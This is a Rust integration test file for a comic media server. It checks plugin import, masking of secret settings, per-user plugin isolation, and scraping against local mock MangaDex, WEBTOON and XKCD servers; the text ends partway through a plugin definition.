use super::*;

#[tokio::test]
async fn ensure_comic_schema_preserves_existing_series_and_initializes_user_plugins() {
    let tmp = TempDir::new().unwrap();
    let db_path = tmp.path().join("legacy_migrate.db");
    let db_url = format!("sqlite:{}", db_path.display());

    // 1. Initialize comic schema and insert a series row
    {
        let mut legacy_models = ModelSet::new();
        register_core_models(&mut legacy_models);
        <ComicSeriesModel as Model>::register(&mut legacy_models);
        <ComicChapterModel as Model>::register(&mut legacy_models);
        <ComicChapterProgressModel as Model>::register(&mut legacy_models);
        <ComicSeriesReaderPrefModel as Model>::register(&mut legacy_models);
        <ComicFavoriteSeriesModel as Model>::register(&mut legacy_models);
        <ComicShelfModel as Model>::register(&mut legacy_models);
        <ComicBookmarkModel as Model>::register(&mut legacy_models);
        let mut legacy_db = Db::builder()
            .models(legacy_models)
            .connect(&db_url)
            .await
            .unwrap();
        legacy_db.push_schema().await.unwrap();

        let now = jiff::Timestamp::now();
        toasty::create!(ComicSeriesModel {
            id: Uuid::now_v7(),
            library_id: Uuid::now_v7(),
            title: "Existing Series",
            sort_title: "Existing Series",
            alt_titles: toasty::Json(vec![]),
            summary: "Preserved",
            writers: toasty::Json(vec![]),
            pencillers: toasty::Json(vec![]),
            publisher: None,
            status: "ongoing",
            reading_direction: "rtl",
            age_rating: None,
            genres: toasty::Json(vec![]),
            tags: toasty::Json(vec![]),
            language: None,
            year: None,
            cover_path: None,
            cover_is_custom: false,
            chapter_count: 1,
            source_kind: "local",
            source_dir: "/legacy",
            online_source_id: None,
            online_comic_url: None,
            online_meta: None,
            metadata_locked: false,
            created_at: now,
            updated_at: now,
        })
        .exec(&mut legacy_db)
        .await
        .unwrap();
    }

    // 2. Re-open with full comic models and run ensure_comic_schema
    let mut full_models = ModelSet::new();
    register_core_models(&mut full_models);
    register_comic_models(&mut full_models);
    let mut db = Db::builder()
        .models(full_models)
        .connect(&db_url)
        .await
        .unwrap();
    ensure_core_schema(&mut db, &db_url).await.unwrap();
    ensure_comic_schema(&mut db, &db_url).await.unwrap();

    // Verify existing ComicSeriesModel row was preserved
    let series_rows = ComicSeriesModel::all().exec(&mut db).await.unwrap();
    assert_eq!(series_rows.len(), 1);
    assert_eq!(series_rows[0].title, "Existing Series");

    // Verify user_plugins-backed comic source repository is usable
    let repo = crate::infra::persistence::repositories::ToastyComicSourceRepository::new(db);
    assert!(
        xmedia_source::crud::SourceRepository::list_all(&repo)
            .await
            .unwrap()
            .is_empty()
    );
}

#[tokio::test]
async fn source_crud_idempotent_import_authz_settings_masking_and_auth_contract() {
    let h = setup_test_harness(true).await;

    // 0. Legacy JSON rule imports are rejected with 400 BAD_REQUEST
    let (st_json, _) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({
            "raw_json": r#"[{"sourceName":"LegacyJsonComic","sourceUrl":"https://legacy.example"}]"#
        })),
    )
    .await;
    assert_eq!(st_json, StatusCode::BAD_REQUEST);

    // 1. Import 3 standard Plugin v2 comic plugins twice (idempotent upsert)
    let seed_plugins = vec![
        r#"export default definePlugin({
            id: "seed.comic.1",
            name: "Seed Comic 1",
            version: "1.0.0",
            domain: "comic",
            baseUrl: "https://seed1.comic.test",
            async search() { return []; },
            async getChapters() { return []; },
            async getPages() { return []; }
        });"#,
        r#"export default definePlugin({
            id: "seed.comic.2",
            name: "Seed Comic 2",
            version: "1.0.0",
            domain: "comic",
            baseUrl: "https://seed2.comic.test",
            async search() { return []; },
            async getChapters() { return []; },
            async getPages() { return []; }
        });"#,
        r#"export default definePlugin({
            id: "seed.comic.3",
            name: "Seed Comic 3",
            version: "1.0.0",
            domain: "comic",
            baseUrl: "https://seed3.comic.test",
            async search() { return []; },
            async getChapters() { return []; },
            async getPages() { return []; }
        });"#,
    ];

    let (st1, b1) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "sources": seed_plugins })),
    )
    .await;
    assert_eq!(st1, StatusCode::OK);
    let rep1: serde_json::Value = serde_json::from_slice(&b1).unwrap();
    assert_eq!(rep1["imported_count"], 3);
    assert_eq!(rep1["updated_count"], 0);

    let (st2, b2) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "sources": seed_plugins })),
    )
    .await;
    assert_eq!(st2, StatusCode::OK);
    let rep2: serde_json::Value = serde_json::from_slice(&b2).unwrap();
    assert_eq!(rep2["imported_count"], 0);
    assert_eq!(rep2["updated_count"], 3);

    // 2. Import an auth + settings comic plugin with secret password masking
    let custom_plugin = r#"export default definePlugin({
        id: "auth.comic",
        name: "Auth Comic",
        version: "1.0.0",
        domain: "comic",
        baseUrl: "https://auth-comic.test",
        group: "Private",
        settings: [
            { key: "user", label: "User", type: "text" },
            { key: "password", label: "Password", type: "password" }
        ],
        auth: {
            password: {
                async login(ctx, { username, password }) {
                    ctx.cookies.set("https://auth-comic.test", "sid=" + username);
                    ctx.storage.set("vip_token", "tok_" + password);
                    return {
                        ok: true,
                        message: "ok",
                        profile: { loggedIn: true, userId: username, nickname: username }
                    };
                }
            },
            async getProfile(ctx) {
                const sid = ctx.cookies.get("https://auth-comic.test", "sid");
                const tok = ctx.storage.get("vip_token");
                return {
                    loggedIn: Boolean(sid),
                    userId: ctx.settings.user || sid || "",
                    vipLabel: tok,
                    message: (ctx.settings.password || "") + "|" + sid
                };
            }
        },
        async search() { return []; },
        async getChapters() { return []; },
        async getPages() { return []; }
    });"#;
    let (st_imp, b_imp) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "content": custom_plugin })),
    )
    .await;
    assert_eq!(st_imp, StatusCode::OK);
    let imp_val: serde_json::Value = serde_json::from_slice(&b_imp).unwrap();
    let auth_id = imp_val["sources"][0]["id"].as_str().unwrap().to_string();

    // Update settings with secret password -> returned summary masks secret
    let (st_set1, b_set1) = json_request(
        &h.app,
        "PUT",
        &format!("/api/v1/plugins/{auth_id}/settings"),
        &h.admin_token,
        Some(serde_json::json!({
            "values": { "user": "alice", "password": "top-secret-password" }
        })),
    )
    .await;
    assert_eq!(st_set1, StatusCode::OK);
    let set1_val: serde_json::Value = serde_json::from_slice(&b_set1).unwrap();
    assert_eq!(set1_val["settings_values"]["user"], "alice");
    assert_eq!(set1_val["settings_values"]["password"], "••••••••");

    // Run password_login auth action -> sets cookie & storage
    let (st_login, b_login) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{auth_id}/auth"),
        &h.admin_token,
        Some(serde_json::json!({
            "action": "password_login",
            "username": "xyz",
            "password": "vip_123"
        })),
    )
    .await;
    assert_eq!(st_login, StatusCode::OK);
    let login_val: serde_json::Value = serde_json::from_slice(&b_login).unwrap();
    assert_eq!(login_val["ok"], true);
    assert_eq!(
        login_val["source"]["cookie_hosts"],
        serde_json::json!(["auth-comic.test"])
    );

    // Re-submit masked placeholder -> preserves secret instead of overwriting
    let (st_set2, _) = json_request(
        &h.app,
        "PUT",
        &format!("/api/v1/plugins/{auth_id}/settings"),
        &h.admin_token,
        Some(serde_json::json!({
            "values": { "user": "alice", "password": "••••••••" }
        })),
    )
    .await;
    assert_eq!(st_set2, StatusCode::OK);

    let (st_prof, b_prof) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{auth_id}/auth"),
        &h.admin_token,
        Some(serde_json::json!({ "action": "status" })),
    )
    .await;
    assert_eq!(st_prof, StatusCode::OK);
    let prof_val: serde_json::Value = serde_json::from_slice(&b_prof).unwrap();
    assert_eq!(prof_val["profile"]["message"], "top-secret-password|xyz");
    assert_eq!(prof_val["profile"]["vip_label"], "tok_vip_123");

    // 3. Disable Auth Comic and verify strict per-user plugin & runtime-state isolation
    let (st_patch, b_patch) = json_request(
        &h.app,
        "PATCH",
        &format!("/api/v1/plugins/{auth_id}"),
        &h.admin_token,
        Some(serde_json::json!({ "enabled": false, "group_name": "UpdatedGroup", "weight": 77 })),
    )
    .await;
    assert_eq!(st_patch, StatusCode::OK);
    let patch_val: serde_json::Value = serde_json::from_slice(&b_patch).unwrap();
    assert_eq!(patch_val["enabled"], false);
    assert_eq!(patch_val["group_name"], "UpdatedGroup");
    assert_eq!(patch_val["weight"], 77);

    // Verify export returns raw JS with application/javascript + nosniff
    let exp_resp = h
        .app
        .clone()
        .oneshot(
            Request::builder()
                .uri(format!("/api/v1/plugins/{auth_id}/export"))
                .header(header::AUTHORIZATION, format!("Bearer {}", h.admin_token))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(exp_resp.status(), StatusCode::OK);
    assert_eq!(
        exp_resp.headers().get(header::CONTENT_TYPE).unwrap(),
        "application/javascript; charset=utf-8"
    );
    assert_eq!(
        exp_resp
            .headers()
            .get(header::X_CONTENT_TYPE_OPTIONS)
            .unwrap(),
        "nosniff"
    );
    let exp_bytes = to_bytes(exp_resp.into_body(), 1024 * 1024).await.unwrap();
    let exp_text = String::from_utf8(exp_bytes.to_vec()).unwrap();
    assert!(exp_text.contains("definePlugin"));

    // Admin GET /api/v1/plugins?domain=comic sees all 4 (including disabled Auth Comic)
    let (st_adm_list, b_adm_list) = json_request(
        &h.app,
        "GET",
        "/api/v1/plugins?domain=comic",
        &h.admin_token,
        None,
    )
    .await;
    assert_eq!(st_adm_list, StatusCode::OK);
    let adm_list: Vec<serde_json::Value> = serde_json::from_slice(&b_adm_list).unwrap();
    assert_eq!(adm_list.len(), 4);

    // Member GET /api/v1/plugins initially sees [] (no cross-user sharing from admin)
    let (st_mem_list, b_mem_list) = json_request(
        &h.app,
        "GET",
        "/api/v1/plugins?domain=comic",
        &h.member_token,
        None,
    )
    .await;
    assert_eq!(st_mem_list, StatusCode::OK);
    let mem_list: Vec<serde_json::Value> = serde_json::from_slice(&b_mem_list).unwrap();
    assert!(mem_list.is_empty());

    // Member receives 404 Not Found when referencing admin's plugin ID across CRUD & online routes
    for (m, u, b) in [
        ("GET", format!("/api/v1/plugins/{auth_id}"), None),
        (
            "PATCH",
            format!("/api/v1/plugins/{auth_id}"),
            Some(serde_json::json!({"enabled":true})),
        ),
        ("DELETE", format!("/api/v1/plugins/{auth_id}"), None),
        ("GET", format!("/api/v1/plugins/{auth_id}/export"), None),
        (
            "PUT",
            format!("/api/v1/plugins/{auth_id}/settings"),
            Some(serde_json::json!({"values":{}})),
        ),
        (
            "POST",
            format!("/api/v1/plugins/{auth_id}/auth"),
            Some(serde_json::json!({"action":"status"})),
        ),
        (
            "POST",
            format!("/api/v1/plugins/{auth_id}/test"),
            Some(serde_json::json!({"mode":"search"})),
        ),
        (
            "POST",
            "/api/v1/comic/online/explore".to_string(),
            Some(serde_json::json!({"source_id": auth_id, "page": 1})),
        ),
        (
            "POST",
            "/api/v1/comic/online/detail".to_string(),
            Some(
                serde_json::json!({"source_id": auth_id, "comic_url": "https://auth-comic.test/1"}),
            ),
        ),
        (
            "POST",
            "/api/v1/comic/online/chapters".to_string(),
            Some(serde_json::json!({"source_id": auth_id, "toc_url": "https://auth-comic.test/1"})),
        ),
        (
            "POST",
            "/api/v1/comic/online/pages".to_string(),
            Some(
                serde_json::json!({"source_id": auth_id, "chapter_url": "https://auth-comic.test/1"}),
            ),
        ),
    ] {
        let (st, _) = json_request(&h.app, m, &u, &h.member_token, b).await;
        assert_eq!(st, StatusCode::NOT_FOUND, "expected 404 on {m} {u}");
    }

    // Member batch operation targeting admin's plugin ID affects 0 rows
    let (st_mem_batch, b_mem_batch) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/batch",
        &h.member_token,
        Some(serde_json::json!({ "ids": [auth_id], "action": "delete" })),
    )
    .await;
    assert_eq!(st_mem_batch, StatusCode::OK);
    let mem_batch_rep: serde_json::Value = serde_json::from_slice(&b_mem_batch).unwrap();
    assert_eq!(mem_batch_rep["affected_count"], 0);

    // Member also gets 404 on image-proxy when referencing admin's source_id
    let proxy_req = Request::builder()
        .uri(format!(
            "/api/v1/comic/online/image-proxy?source_id={auth_id}&url=https://auth-comic.test/p.png"
        ))
        .header(header::AUTHORIZATION, format!("Bearer {}", h.member_token))
        .body(Body::empty())
        .unwrap();
    let proxy_resp = h.app.clone().oneshot(proxy_req).await.unwrap();
    assert_eq!(proxy_resp.status(), StatusCode::NOT_FOUND);

    // Member imports the same JS plugin -> receives a distinct id with isolated runtime state
    let (st_mem_imp, b_mem_imp) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.member_token,
        Some(serde_json::json!({ "content": custom_plugin })),
    )
    .await;
    assert_eq!(st_mem_imp, StatusCode::OK);
    let mem_imp_val: serde_json::Value = serde_json::from_slice(&b_mem_imp).unwrap();
    assert_eq!(mem_imp_val["imported_count"], 1);
    let mem_auth_id = mem_imp_val["sources"][0]["id"]
        .as_str()
        .unwrap()
        .to_string();
    assert_ne!(mem_auth_id, auth_id);
    assert!(mem_imp_val["sources"][0]["settings_values"]["user"].is_null());
    assert_eq!(mem_imp_val["sources"][0]["settings_values"]["password"], "");
    assert!(
        mem_imp_val["sources"][0]["cookie_hosts"]
            .as_array()
            .unwrap()
            .is_empty()
    );

    // Member mutates their own settings & auth without affecting admin's
    let (st_mem_set, _) = json_request(
        &h.app,
        "PUT",
        &format!("/api/v1/plugins/{mem_auth_id}/settings"),
        &h.member_token,
        Some(serde_json::json!({
            "values": { "user": "bob", "password": "bob-secret-password" }
        })),
    )
    .await;
    assert_eq!(st_mem_set, StatusCode::OK);

    let (st_mem_login, _) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{mem_auth_id}/auth"),
        &h.member_token,
        Some(serde_json::json!({
            "action": "password_login",
            "username": "bob_sid",
            "password": "bob_456"
        })),
    )
    .await;
    assert_eq!(st_mem_login, StatusCode::OK);

    // Admin settings, cookies, storage, reorder, batch, delete remain completely isolated
    let (st_adm_chk, b_adm_chk) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{auth_id}/auth"),
        &h.admin_token,
        Some(serde_json::json!({ "action": "status" })),
    )
    .await;
    assert_eq!(st_adm_chk, StatusCode::OK);
    let adm_chk_val: serde_json::Value = serde_json::from_slice(&b_adm_chk).unwrap();
    assert_eq!(adm_chk_val["profile"]["message"], "top-secret-password|xyz");
    assert_eq!(adm_chk_val["profile"]["vip_label"], "tok_vip_123");

    let (st_reord, _) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/reorder?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "ordered_ids": [auth_id] })),
    )
    .await;
    assert_eq!(st_reord, StatusCode::OK);

    let (st_batch, b_batch) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/batch",
        &h.admin_token,
        Some(serde_json::json!({ "ids": [auth_id], "action": "delete" })),
    )
    .await;
    assert_eq!(st_batch, StatusCode::OK);
    let batch_rep: serde_json::Value = serde_json::from_slice(&b_batch).unwrap();
    assert_eq!(batch_rep["affected_count"], 1);

    // Member's own plugin remains intact after admin deletes admin's copy
    let (st_mem_after, b_mem_after) = json_request(
        &h.app,
        "GET",
        "/api/v1/plugins?domain=comic",
        &h.member_token,
        None,
    )
    .await;
    assert_eq!(st_mem_after, StatusCode::OK);
    let mem_after: Vec<serde_json::Value> = serde_json::from_slice(&b_mem_after).unwrap();
    assert_eq!(mem_after.len(), 1);
    assert_eq!(mem_after[0]["id"], mem_auth_id);
}

#[derive(Deserialize)]
struct MdSearchQuery {
    offset: Option<u32>,
}

#[derive(Deserialize)]
struct WebtoonListQuery {
    sort: Option<String>,
    page: Option<u32>,
}

#[tokio::test]
async fn mock_mangadex_webtoon_xkcd_full_e2e_replay_and_test_modes() {
    let png = valid_png_bytes();
    let jpeg = valid_jpeg_bytes();
    let png_md = png.clone();
    let jpeg_wt = jpeg.clone();
    let png_xkcd = png.clone();

    let mock_app = Router::new()
        // --- MangaDex API v5 ---
        .route(
            "/manga",
            get(|headers: HeaderMap, Query(q): Query<MdSearchQuery>| async move {
                let ua = headers
                    .get(header::USER_AGENT)
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("");
                if ua != "xmedia/0.1.0" {
                    return Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "text/html")
                        .body(Body::from("<html>bot challenge</html>"))
                        .unwrap();
                }
                let offset = q.offset.unwrap_or(0);
                let payload = serde_json::json!({
                    "result": "ok",
                    "data": [{
                        "id": format!("md-yotsuba-{offset}"),
                        "attributes": {
                            "title": { "ja-ro": "Yotsuba to!" },
                            "altTitles": [{ "en": format!("Yotsuba&! (off={offset})") }],
                            "description": { "en": "Slice of life manga" },
                            "tags": [{ "attributes": { "name": { "en": "Comedy" } } }]
                        },
                        "relationships": [
                            { "type": "author", "attributes": { "name": "Azuma Kiyohiko" } },
                            { "type": "cover_art", "attributes": { "fileName": "cov1.jpg" } }
                        ]
                    }]
                });
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "application/json")
                    .body(Body::from(payload.to_string()))
                    .unwrap()
            }),
        )
        .route(
            "/manga/{id}",
            get(|AxumPath(id): AxumPath<String>| async move {
                let payload = serde_json::json!({
                    "result": "ok",
                    "data": {
                        "id": id,
                        "attributes": {
                            "title": { "ja-ro": "Yotsuba to!" },
                            "altTitles": [{ "en": "Yotsuba&!" }],
                            "description": { "en": "Detailed description" },
                            "status": "ongoing",
                            "tags": [{ "attributes": { "name": { "en": "Slice of Life" } } }]
                        },
                        "relationships": [
                            { "type": "author", "attributes": { "name": "Azuma Kiyohiko" } },
                            { "type": "cover_art", "attributes": { "fileName": "cov_detail.jpg" } }
                        ]
                    }
                });
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "application/json")
                    .body(Body::from(payload.to_string()))
                    .unwrap()
            }),
        )
        .route(
            "/manga/{id}/feed",
            get(|Query(q): Query<MdSearchQuery>| async move {
                let offset = q.offset.unwrap_or(0);
                let data = if offset == 0 {
                    serde_json::json!([
                        { "id": "ch-ext", "attributes": { "volume": "1", "chapter": "0", "title": "External", "externalUrl": "https://mangaplus.example", "pages": 10, "readableAt": "2026-01-01T00:00:00Z" } },
                        { "id": "ch-1", "attributes": { "volume": "1", "chapter": "1", "title": "Moving", "externalUrl": null, "pages": 2, "readableAt": "2026-01-02T00:00:00Z" } }
                    ])
                } else {
                    serde_json::json!([
                        { "id": "ch-2", "attributes": { "volume": "1", "chapter": "2", "title": null, "externalUrl": null, "pages": 1, "readableAt": "2026-01-03T00:00:00Z" } }
                    ])
                };
                let payload = serde_json::json!({
                    "data": data,
                    "limit": 100,
                    "offset": offset,
                    "total": 150
                });
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "application/json")
                    .body(Body::from(payload.to_string()))
                    .unwrap()
            }),
        )
        .route(
            "/at-home/server/{id}",
            get(|headers: HeaderMap| async move {
                let host = headers
                    .get(header::HOST)
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("127.0.0.1");
                let payload = serde_json::json!({
                    "baseUrl": format!("http://{host}"),
                    "chapter": {
                        "hash": "abc123",
                        "dataSaver": ["page1.png", "page2.png"]
                    }
                });
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "application/json")
                    .body(Body::from(payload.to_string()))
                    .unwrap()
            }),
        )
        .route(
            "/data-saver/abc123/{file}",
            get(move |headers: HeaderMap| {
                let bytes = png_md.clone();
                async move {
                    let ua = headers
                        .get(header::USER_AGENT)
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("");
                    if ua != "xmedia/0.1.0" {
                        return Response::builder()
                            .status(StatusCode::FORBIDDEN)
                            .body(Body::from("bad ua"))
                            .unwrap();
                    }
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "image/png")
                        .body(Body::from(bytes))
                        .unwrap()
                }
            }),
        )
        // --- WEBTOON EN ---
        .route(
            "/en/search",
            get(|headers: HeaderMap| async move {
                let ua = headers
                    .get(header::USER_AGENT)
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("");
                if !ua.contains("Windows NT 10.0") {
                    return Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "text/html")
                        .body(Body::from("<div>m.webtoons.com mobile</div>"))
                        .unwrap();
                }
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from(
                        r#"<ul class="webtoon_list">
                            <li>
                                <a href="/en/fantasy/tog/list?title_no=8136">
                                    <img src="/wt/cover.jpg">
                                    <p class="title">Tower of God</p>
                                    <p class="author">SIU</p>
                                    <p class="genre">Fantasy</p>
                                </a>
                            </li>
                        </ul>"#,
                    ))
                    .unwrap()
            }),
        )
        .route(
            "/en/fantasy/tog/list",
            get(|Query(q): Query<WebtoonListQuery>| async move {
                if q.sort.is_none() {
                    return Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "text/html")
                        .body(Body::from(
                            r#"<html><head><meta property="og:image" content="/wt/og.jpg"></head><body>
                                <div class="detail_header">
                                    <h1 class="subj">Tower of God</h1>
                                    <div class="author_area">SIU<button class="ico_info2">author info</button></div>
                                    <h2 class="genre">Fantasy</h2>
                                </div>
                                <p class="summary">Climb the tower</p>
                                <p class="day_info">EVERY SUNDAY</p>
                            </body></html>"#,
                        ))
                        .unwrap();
                }
                assert_eq!(q.sort.as_deref(), Some("oldest"));
                let page = q.page.unwrap_or(1);
                let html = if page == 1 {
                    r##"<html><head><meta property="og:image" content="/wt/og.jpg"></head><body>
                        <div class="detail_header">
                            <h1 class="subj">Tower of God</h1>
                            <div class="author_area">SIU<button class="ico_info2">author info</button></div>
                            <h2 class="genre">Fantasy</h2>
                        </div>
                        <p class="summary">Climb the tower</p>
                        <p class="day_info">EVERY SUNDAY</p>
                        <ul id="_listUl">
                            <li class="_episodeItem"><a href="/en/fantasy/tog/ep1/viewer"><span class="subj"><span>Ep. 1</span></span><span class="date">2025-07-08</span></a></li>
                        </ul>
                        <div class="paginate"><a aria-current="true" href="#">1</a><a href="/en/fantasy/tog/list?title_no=8136&sort=oldest&page=2">2</a></div>
                    </body></html>"##
                } else {
                    r##"<html><body>
                        <ul id="_listUl">
                            <li class="_episodeItem"><a href="/en/fantasy/tog/ep2/viewer"><span class="subj"><span>Ep. 2</span></span><span class="date">2025-07-15</span></a></li>
                        </ul>
                        <div class="paginate"><a href="?page=1">1</a><a aria-current="true" href="#">2</a><span class="pg_next off"></span></div>
                    </body></html>"##
                };
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from(html))
                    .unwrap()
            }),
        )
        .route(
            "/en/fantasy/tog/ep1/viewer",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from(
                        r#"<div id="_imageList">
                            <img class="_images" data-url="/wt-cdn/p1.jpg">
                            <img class="_images" data-url="/wt-cdn/p2.jpg">
                        </div>
                        <div class="bottom_carousel">
                            <img data-url="/wt-cdn/carousel_ignore.jpg">
                        </div>"#,
                    ))
                    .unwrap()
            }),
        )
        .route(
            "/wt-cdn/{file}",
            get(move |headers: HeaderMap| {
                let bytes = jpeg_wt.clone();
                async move {
                    let referer = headers
                        .get(header::REFERER)
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("");
                    if referer != "https://www.webtoons.com/" {
                        return Response::builder()
                            .status(StatusCode::FORBIDDEN)
                            .body(Body::from("hotlink forbidden"))
                            .unwrap();
                    }
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "image/jpeg")
                        .body(Body::from(bytes))
                        .unwrap()
                }
            }),
        )
        // --- XKCD ---
        .route(
            "/archive/",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from(
                        r#"<a href="/3327/" title="2026-11-20">Plate Maintenance</a><br/><a href="/1/" title="2006-01-01">Barrel - Part 1</a>"#,
                    ))
                    .unwrap()
            }),
        )
        .route(
            "/3327/info.0.json",
            get(|headers: HeaderMap| async move {
                let host = headers
                    .get(header::HOST)
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("127.0.0.1");
                let payload = serde_json::json!({
                    "num": 3327,
                    "safe_title": "Plate Maintenance",
                    "img": format!("http://{host}/comics/plate.png"),
                    "alt": "Comic alt text",
                    "year": "2026",
                    "month": "11",
                    "day": "20"
                });
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "application/json")
                    .body(Body::from(payload.to_string()))
                    .unwrap()
            }),
        )
        .route(
            "/comics/plate.png",
            get(move || {
                let bytes = png_xkcd.clone();
                async move {
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "image/png")
                        .body(Body::from(bytes))
                        .unwrap()
                }
            }),
        );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        axum::serve(listener, mock_app).await.unwrap();
    });
    let base = format!("http://{addr}");

    let md_plugin = format!(
        r#"export default definePlugin({{
            id: "mangadex.en",
            name: "MangaDex EN",
            version: "2.0.0",
            domain: "comic",
            baseUrl: "{base}",
            readingDirection: "rtl",
            headers: {{ "User-Agent": "xmedia/0.1.0", "accept": "application/json" }},
            mediaHeaders: {{ "User-Agent": "xmedia/0.1.0" }},
            exploreCategories: [
                {{ title: "Popular", id: "popular" }},
                {{ title: "Latest", id: "latest" }},
                {{ title: "Top Rated", id: "top" }}
            ],
            parseList(res) {{
                const data = (res.json() || {{}}).data || [];
                return data.map(m => {{
                    const alt = ((m.attributes || {{}}).altTitles || []).find(a => a.en);
                    const title = (alt && alt.en) || (m.attributes.title && m.attributes.title["ja-ro"]) || "";
                    const authorRel = (m.relationships || []).find(r => r.type === "author");
                    return {{
                        title,
                        author: (authorRel && authorRel.attributes && authorRel.attributes.name) || "",
                        comicUrl: "{base}/manga/" + m.id
                    }};
                }});
            }},
            async search(ctx, {{ keyword, page }}) {{
                const offset = ((page || 1) - 1) * 20;
                const res = ctx.http.get("{base}/manga", {{ query: {{ title: keyword, offset }} }});
                return this.parseList(res);
            }},
            async explore(ctx, {{ page }}) {{
                const offset = ((page || 1) - 1) * 20;
                const res = ctx.http.get("{base}/manga", {{ query: {{ offset }} }});
                return this.parseList(res);
            }},
            async getDetail(ctx, {{ comicUrl }}) {{
                const d = (ctx.http.get(comicUrl).json() || {{}}).data || {{}};
                const authorRel = (d.relationships || []).find(r => r.type === "author");
                return {{
                    title: (d.attributes && d.attributes.title && d.attributes.title["ja-ro"]) || "Manga",
                    author: (authorRel && authorRel.attributes && authorRel.attributes.name) || "",
                    intro: (d.attributes && d.attributes.description && d.attributes.description.en) || "",
                    tocUrl: "{base}/manga/" + d.id + "/feed",
                    readingDirection: "rtl"
                }};
            }},
            async getChapters(ctx, {{ tocUrl }}) {{
                const out = [];
                let offset = 0;
                while (true) {{
                    const j = ctx.http.get(tocUrl, {{ query: {{ offset }} }}).json() || {{}};
                    for (const c of (j.data || [])) {{
                        const a = c.attributes || {{}};
                        if (a.externalUrl) continue;
                        const label = "Vol." + (a.volume || "1") + " Ch." + (a.chapter || "0") + (a.title ? " " + a.title : "");
                        out.push({{ title: label, url: "{base}/at-home/server/" + c.id }});
                    }}
                    offset += (j.limit || 100);
                    if (!j.total || offset >= j.total) break;
                }}
                return out;
            }},
            async getPages(ctx, {{ chapterUrl }}) {{
                ctx.log("fetching mangadex pages");
                const j = ctx.http.get(chapterUrl).json() || {{}};
                const ch = j.chapter || {{}};
                return (ch.dataSaver || []).map(f => j.baseUrl + "/data-saver/" + ch.hash + "/" + f);
            }}
        }});"#
    );

    let wt_plugin = format!(
        r#"export default definePlugin({{
            id: "webtoon.en",
            name: "WEBTOON EN",
            version: "2.0.0",
            domain: "comic",
            baseUrl: "{base}",
            readingDirection: "webtoon",
            headers: {{
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0.0.0",
                "Referer": "https://www.webtoons.com/"
            }},
            mediaHeaders: {{
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0.0.0",
                "Referer": "https://www.webtoons.com/"
            }},
            async search(ctx, {{ keyword }}) {{
                const html = ctx.http.get("{base}/en/search", {{ query: {{ keyword }} }}).text;
                return ctx.html.selectList(html, "ul.webtoon_list li").map(li => ({{
                    title: ctx.html.selectText(li, "p.title@text"),
                    author: ctx.html.selectText(li, "p.author@text"),
                    comicUrl: ctx.html.selectText(li, "a@href", "{base}")
                }}));
            }},
            async getDetail(ctx, {{ comicUrl }}) {{
                const html = ctx.http.get(comicUrl).text;
                return {{
                    title: ctx.html.selectText(html, "h1.subj@text"),
                    author: ctx.html.selectText(html, "div.author_area@ownText").trim(),
                    intro: ctx.html.selectText(html, "p.summary@text"),
                    tocUrl: comicUrl + (comicUrl.includes("?") ? "&" : "?") + "sort=oldest",
                    readingDirection: "webtoon"
                }};
            }},
            async getChapters(ctx, {{ tocUrl }}) {{
                const chapters = [];
                let url = tocUrl;
                const seen = new Set();
                while (url && !seen.has(url)) {{
                    seen.add(url);
                    const html = ctx.http.get(url).text;
                    for (const li of ctx.html.selectList(html, "ul#_listUl li._episodeItem")) {{
                        chapters.push({{
                            title: ctx.html.selectText(li, "span.subj span@text"),
                            url: ctx.html.selectText(li, "a@href", "{base}")
                        }});
                    }}
                    const next = ctx.html.selectText(html, "div.paginate a[aria-current=true] + a@href", "{base}");
                    url = next || "";
                }}
                return chapters;
            }},
            async getPages(ctx, {{ chapterUrl }}) {{
                const html = ctx.http.get(chapterUrl).text;
                return ctx.html.selectList(html, "div#_imageList img._images").map(img =>
                    ctx.html.selectText(img, "img@data-url", "{base}")
                );
            }}
        }});"#
    );

    let xkcd_plugin = format!(
